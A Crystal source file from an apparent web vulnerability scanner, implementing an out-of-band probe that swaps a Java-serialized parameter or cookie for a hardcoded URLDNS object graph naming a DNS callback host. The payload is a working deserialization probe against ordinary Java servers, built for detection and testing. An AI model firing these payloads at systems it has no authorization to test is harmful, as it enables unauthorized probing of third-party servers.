require "uri"
require "base64"
require "./types"
require "./insertion_points"
require "../out_of_band"
require "../passive/serialized_object"
require "../../fuzz/content_length"
require "../../proxy/codec/http1"

module Gori
  module Probe
    module Active
      # Java deserialization of client-controlled data, OUT-OF-BAND. Passive `serialized_object`
      # points at a Java serialization stream riding in a parameter or cookie; whether the server
      # hands it to `ObjectInputStream.readObject` is what this probe asks. It puts a URLDNS
      # object graph in that value's place: a `java.util.HashMap` whose one key is a
      # `java.net.URL` with its cached hash cleared. Deserializing the map rehashes the key, and
      # `URLStreamHandler.hashCode` resolves the URL's host, the minted OAST host. No gadget
      # chain, no code runs; the proof is the DNS lookup, promoted by `OutOfBand.sweep`.
      #
      # Planned only when the project has an OAST minter and the FIRST query parameter, form or
      # JSON field, or crumb of the first Cookie header whose value is a Java stream in an encoding
      # passive recognises (`SerializedObject::JAVA_B64`, `.java_hex`) that actually DECODES to
      # `AC ED 00 05` and more. The replacement keeps that encoding: base64 standard or url-safe,
      # with or without padding, hex in its case, percent-encoded when the original was. One
      # request per flow. Multipart bodies are not slots (`InsertionPoints` has none).
      #
      # Methods as `ssrf_oast`: GET and HEAD by default, any method under `allow_unsafe`, which is
      # what lets a form or JSON body slot be probed at all.
      #
      # The stream is the JDK's own bytes for `new HashMap<URL,String>()` holding
      # `new URL("http://<host>")` with `hashCode` -1 and the value `"gori"`, captured from
      # OpenJDK 21 (`spec/support/serialized_vectors.cr`). The host is the only variable: the
      # authority string carries it with its u2 length, and `host` is a back-reference to that
      # string, so a host longer than a DNS name (253, which `HOST` bounds) or with bytes outside one
      # is refused.
      #
      # Inert without DNS. A provider that mints an HTTP URL (webhook.site, postbin, custom-http)
      # carries its token in the path, which a DNS lookup never sends, so with those the rule
      # plans nothing rather than spend a request that cannot promote. interactsh and BOAST put
      # the token in the host and are the providers this check works with.
      class JavaDeserializationOast < Rule
        # Everything before the URL's authority string, and everything after it.
        STREAM_HEAD = ("aced0005737200116a6176612e7574696c2e486173684d61700507dac1c31660d10300024600" \
                       "0a6c6f6164466163746f724900097468726573686f6c6478703f4000000000000c7708000000" \
                       "10000000017372000c6a6176612e6e65742e55524c962537361afce4720300074900086861" \
                       "7368436f6465490004706f72744c0009617574686f726974797400124c6a6176612f6c616e" \
                       "672f537472696e673b4c000466696c6571007e00034c0004686f737471007e00034c000870" \
                       "726f746f636f6c71007e00034c000372656671007e00037870ffffffffffffffff").hexbytes
        STREAM_TAIL = "74000071007e0005740004687474707078740004676f726978".hexbytes
        MAGIC       = Bytes[0xac, 0xed, 0x00, 0x05]

        HOST     = /\A[A-Za-z0-9](?:[A-Za-z0-9.\-]{0,251}[A-Za-z0-9])?\z/
        B64      = /\A[A-Za-z0-9+\/]+={0,2}\z/
        B64_URL  = /\A[A-Za-z0-9_\-]+={0,2}\z/
        HEX_TEXT = /\A(?:[0-9a-fA-F]{2})+\z/

        enum Encoding
          Base64
          Base64Url
          HexLower
          HexUpper
        end

        # How a captured value spelled its stream, so the replacement is spelled the same way.
        record Form, encoding : Encoding, padded : Bool, percent : Bool

        def info : RuleInfo
          RuleInfo.new("java_deserialization_oast", "Java deserialization (out-of-band)",
            "Replaces one parameter or cookie that carries a Java serialization stream with a URLDNS " \
            "object graph naming an OAST host; flags the finding when the server resolves it.",
            Category::ACTIVE)
        end

        def dedup_key(detail : Store::FlowDetail, opts : Options = Options::DEFAULT) : String?
          return nil unless opts.oob
          surface, slot, _ = gate(detail, opts) || return nil
          InsertionPoints.dedup_key(info.id, detail, surface.method, surface.path, [slot])
        end

        def plan(detail : Store::FlowDetail, opts : Options = Options::DEFAULT) : Plan?
          minter = opts.oob || return nil
          surface, slot, form = gate(detail, opts) || return nil
          payload, token, session_id = minter.mint || return nil
          host = lookup_host(payload) || return nil
          return nil unless host.downcase.includes?(token.downcase)
          stream = JavaDeserializationOast.stream(host) || return nil
          wire = JavaDeserializationOast.encode(stream, form)
          request = InsertionPoints.build(detail, [replacement(slot, wire)])
          request = Fuzz::ContentLength.sync(request, true) if slot.loc.form? || slot.loc.json?
          candidate = OutOfBand::Candidate.new(
            token: token, payload: payload, session_id: session_id,
            code: "java_deserialization_oast", title: "Java deserialization of untrusted data (out-of-band)",
            severity: Store::Severity::High,
            evidence: "#{slot.loc.label} `#{slot.name}` replaced with a URLDNS object graph"[0, 120])
          Plan.new(request, [Param.new(slot.loc.label, slot.name, token)],
            InsertionPoints.dedup_key(info.id, detail, surface.method, surface.path, [slot]), oob: [candidate])
        end

        # Blind by construction: promotion happens in `OutOfBand.sweep` when the lookup arrives.
        def detections(plan : Plan, result : Repeater::Result, detail : Store::FlowDetail) : Array(Detection)
          [] of Detection
        end

        # The URLDNS stream naming `host`, or nil for a host no DNS name could be.
        def self.stream(host : String) : Bytes?
          return nil unless HOST.matches?(host)
          io = IO::Memory.new(STREAM_HEAD.size + host.bytesize + STREAM_TAIL.size + 3)
          io.write(STREAM_HEAD)
          io.write_byte(0x74_u8)
          io.write_bytes(host.bytesize.to_u16, IO::ByteFormat::BigEndian)
          io << host
          io.write(STREAM_TAIL)
          io.to_slice
        end

        # How `raw` (a wire value; `percent` says whether it may be percent-encoded) spells a Java
        # stream, or nil when it is not one that decodes.
        def self.form_of(raw : String, percent : Bool = true) : Form?
          pct = percent && raw.includes?('%')
          text = Utf8.subject(pct ? URI.decode(raw) : raw)
          if text.starts_with?(Passive::SerializedObject::JAVA_B64)
            base64_form(text, pct)
          elsif Passive::SerializedObject.java_hex.matches?(text) && text.matches?(HEX_TEXT) && text.size > 8
            Form.new(text.matches?(/[A-F]/) ? Encoding::HexUpper : Encoding::HexLower, false, pct)
          end
        rescue ArgumentError
          nil
        end

        # Whole-value validity from the alphabet and the length; only the first six bytes are
        # decoded, to read the magic, so a long value costs one regex pass.
        private def self.base64_form(text : String, pct : Bool) : Form?
          std = text.matches?(B64)
          url = !std && text.matches?(B64_URL)
          return nil unless std || url
          body = text.rstrip('=')
          return nil if body.size < 8 || body.size % 4 == 1 || (body.size < text.size && text.size % 4 != 0)
          return nil unless Base64.decode(body[0, 8])[0, 4] == MAGIC
          Form.new(url ? Encoding::Base64Url : Encoding::Base64, body.size < text.size, pct)
        rescue Base64::Error
          nil
        end

        def self.encode(data : Bytes, form : Form) : String
          text = case form.encoding
                 in .base64?     then form.padded ? Base64.strict_encode(data) : Base64.strict_encode(data).rstrip('=')
                 in .base64_url? then Base64.urlsafe_encode(data, padding: form.padded)
                 in .hex_lower?  then data.hexstring
                 in .hex_upper?  then data.hexstring.upcase
                 end
          form.percent ? URI.encode_www_form(text, space_to_plus: false) : text
        end

        # {surface, the first Java-stream slot, its form} across query, body and first-Cookie crumbs.
        private def gate(detail : Store::FlowDetail, opts : Options) : {InsertionPoints::Surface, InsertionPoints::Slot, Form}?
          head = detail.request_head
          return nil if Proxy::Codec::Http1.obfuscated_header?(head)
          method, _, malformed = Proxy::Codec::Http1.parse_request_line(head)
          return nil if malformed || !method_allowed?(method.upcase, opts)
          locations = InsertionPoints.body_eligible?(detail) ? InsertionPoints::DEFAULT_LOCATIONS : [Miner::Location::Query]
          surface = InsertionPoints.enumerate(detail, opts, locations) || return nil
          (surface.slots.first(opts.max_params) + cookie_slots(head)).each do |slot|
            # A JSON string is not URL-encoded, so a `%` there is part of the value.
            form = JavaDeserializationOast.form_of(slot.raw_value, !slot.loc.json?) || next
            return {surface, slot, form}
          end
          nil
        end

        # The crumbs of the first Cookie header, none whose name repeats: `build` rewrites the
        # first crumb of a name, and a server reading a second copy would see the original.
        private def cookie_slots(head : Bytes) : Array(InsertionPoints::Slot)
          line = Proxy::Codec::Http1.parse_request_head(head).headers.get_all("Cookie").first? || return [] of InsertionPoints::Slot
          crumbs = line.split(';').compact_map do |crumb|
            name, eq, value = crumb.partition('=')
            next if eq.empty? || !Miner::Inject.valid_cookie_name?(name.strip)
            {name.strip, value.strip}
          end
          counts = crumbs.tally_by(&.[0])
          crumbs.compact_map do |(name, value)|
            next if counts[name] > 1
            InsertionPoints::Slot.new(Miner::Location::Cookies, -1, name, name, value, value)
          end
        end

        # Query and form values are spliced as wire text (`Change#replace` would percent-encode
        # them a second way); a JSON string or cookie value takes it as the value itself.
        private def replacement(slot : InsertionPoints::Slot, wire : String) : {InsertionPoints::Slot, InsertionPoints::Change}
          if slot.loc.query? || slot.loc.form?
            {slot.copy_with(raw_value: ""), InsertionPoints::Change.new(prefix: wire)}
          else
            {slot, InsertionPoints::Change.new(replace: wire)}
          end
        end

        # The DNS name to look up: a bare-host payload as minted, a URL payload's host.
        private def lookup_host(payload : String) : String?
          host = payload.includes?("://") ? URI.parse(payload).host : payload.partition('/')[0]
          host && HOST.matches?(host) ? host : nil
        rescue URI::Error
          nil
        end
      end
    end
  end
end
